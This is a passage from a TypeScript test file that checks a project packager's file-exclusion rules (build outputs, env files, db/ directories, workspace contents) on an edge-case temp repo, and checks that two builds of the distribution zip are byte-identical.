  // Adversarial mini-repo: every exclusion class plus the boundary cases —
  // a FILE named "db" (only the db/ DIRECTORY is excluded), the workspace
  // mount marker (kept) beside workspace contents (dropped), a symlink
  // (never packed), local env files, sandbox artifacts and build outputs.
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "aether-pkg-"));
  const put = (rel: string, content = "x\n"): string => {
    const abs = path.join(root, rel);
    fs.mkdirSync(path.dirname(abs), { recursive: true });
    fs.writeFileSync(abs, content, "utf8");
    return abs;
  };
  try {
    put("package.json");
    put("README.md");
    put("keep.ts");
    // A FILE named "db" under a nested app dir: only the db/ DIRECTORY is
    // excluded by name — a file with that name (at any depth) is packable.
    put("apps/studio/db", "a file NAMED db is packable — only a db/ directory is excluded\n");
    put("app.log");
    put(".env");
    put(".env.local");
    put("local-notes.md");
    put("Caddyfile");
    put("next-env.d.ts");
    put("node_modules/pkg/a.js");
    put("dist/out.js");
    put(".next/cache.txt");
    put(".aether/ledger.db");
    put("db/local.db");
    put("db-dir-inside/local.db");
    put("skills/x.md");
    put("coverage/c.js");
    put("tool-results/t.js");
    put("tests/f.js");
    put("out/o.js");
    put("apps/studio/x.ts");
    put("src/y.ts");
    put("workspace/.gitkeep", "");
    put("workspace/junk.txt");
    fs.symlinkSync(path.join(root, "keep.ts"), path.join(root, "link.ts"));

    const files = packager.collectFiles(root, null);
    // Exact set semantics: the 8 packable files and NOTHING else — a FILE named
    // `db` is packable and a directory merely CONTAINING "db" in its name
    // (`db-dir-inside`) is not the excluded `db/` directory, while a real
    // `db/local.db` and every other bloat class is dropped.
    assert.deepEqual(
      [...files].sort(),
      [
        "README.md",
        "apps/studio/db",
        "apps/studio/x.ts",
        "db-dir-inside/local.db",
        "keep.ts",
        "package.json",
        "src/y.ts",
        "workspace/.gitkeep",
      ].sort(),
      `the adversarial walk must keep exactly the 8 clean files: ${JSON.stringify(files)}`,
    );

    // DETERMINISM (the in-script self-check's logic, pinned from outside):
    // two independent walks build byte-identical archives.
    const first = packager.buildZip(root, files);
    const second = packager.buildZip(root, packager.collectFiles(root, null));
    assert.ok(first.equals(second), "two builds of the same tree are byte-identical");

    // A zip READER (the central-directory parser) sees exactly the kept files
    // plus deterministic directory entries — and NO entry for any excluded dir.
    const names = packager.listZipEntries(first);
    const fileNames = names.filter((name) => !name.endsWith("/"));
    assert.deepEqual(
      [...fileNames].sort(),
      [
        "README.md",
        "apps/studio/db",
        "apps/studio/x.ts",
        "db-dir-inside/local.db",
        "keep.ts",
        "package.json",
        "src/y.ts",
        "workspace/.gitkeep",
      ].sort(),
    );
    for (const dirEntry of ["apps/", "apps/studio/", "src/", "workspace/"]) {
      assert.ok(names.includes(dirEntry), `directory entry ${dirEntry} is present`);
    }
    assert.ok(!names.includes("db/"), "the excluded db/ directory produces no db/ entry");
    for (const banned of ["node_modules", "dist", ".next", ".aether", "skills", "coverage", "tool-results", "tests", "out"]) {
      assert.ok(
        !names.some((name) => name.split("/").includes(banned)),
        `no ${banned} entry can ship`,
      );
    }
    assert.ok(!names.some((name) => name.endsWith(".log") || name.endsWith(".pem")), "no .log/.pem entries ship");
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test("(x7) the distribution zip is byte-reproducible across two independent runs and self-verifies", async () => {
  // End-to-end determinism: two separate `node scripts/package.mjs` processes
  // over the REAL repo must produce byte-identical archives (the sha256 check
  // operators are told to run by hand, executed by the battery instead), and
  // the script's own self-verification must pass loudly in both runs.
  const packager = await loadPackager();
  const runPackager = (out: string) =>
    new Promise<{ code: number; stdout: string; stderr: string }>((resolve) => {
      execFile("node", [path.join(REPO_ROOT, "scripts", "package.mjs"), out], (error, stdout, stderr) => {
        resolve({ code: error ? (error.code as number) ?? 1 : 0, stdout: String(stdout), stderr: String(stderr) });
      });
    });
  const outA = path.join(os.tmpdir(), `aether-dist-a-${process.pid}.zip`);
  const outB = path.join(os.tmpdir(), `aether-dist-b-${process.pid}.zip`);
  try {
    for (const out of [outA, outB]) {
      const run = await runPackager(out);
      assert.equal(run.code, 0, `packager failed: ${run.stderr}`);
      assert.ok(run.stdout.includes("self-verification passed"), "self-verification passed in-process");
      assert.ok(run.stdout.includes("byte-reproducible build: ok"), "the determinism rule reports ok");
    }
    const bytesA = fs.readFileSync(outA);
    const bytesB = fs.readFileSync(outB);
    assert.ok(bytesA.equals(bytesB), "two independent packager runs are byte-identical");
    const { createHash } = await import("node:crypto");
    const digest = (buffer: Buffer) => createHash("sha256").update(buffer).digest("hex");
    assert.equal(digest(bytesA), digest(bytesB), "sha256(battery): the archives are reproducible");

    // The invariants a zip READER sees on the real distribution: package.json
    // top-level, no wrapping root, zero bloat classes, workspace as a mount
    // point only, and the P7 regression (tsconfig.tsbuildinfo) stays dead.
    const names = packager.listZipEntries(bytesA);
    const files = names.filter((name) => !name.endsWith("/"));
    assert.ok(files.includes("package.json"), "package.json at the zip root");
    const roots = new Set(names.map((name) => name.split("/")[0]));
    assert.ok(roots.size > 1, `no wrapping root directory (${JSON.stringify([...roots])})`);
    for (const banned of ["node_modules", "dist", ".next", ".aether", "skills", "coverage", "tool-results"]) {
      assert.ok(
        !names.some((name) => name.split("/").includes(banned)),
        `no ${banned} entries ship`,
      );
    }
    assert.ok(!names.some((name) => name.includes(".tsbuildinfo")), "no tsbuildinfo ships (P7)");
    const dbDirEntries = names.filter((name) => {
      const parts = name.split("/");
      return parts.slice(0, -1).includes("db") || (name.endsWith("/") && parts.includes("db"));
    });
    assert.equal(dbDirEntries.length, 0, "no db/ directory entries ship");
    const workspaceShipped = files.filter((name) => name.startsWith("workspace/"));
    assert.ok(
      workspaceShipped.every((name) => name === "workspace/.gitkeep"),
      `only the .gitkeep marker may ship under workspace/ (the mount point itself is optional): ${JSON.stringify(workspaceShipped)}`,
    );
  } finally {
    fs.rmSync(outA, { force: true });
    fs.rmSync(outB, { force: true });
  }
});
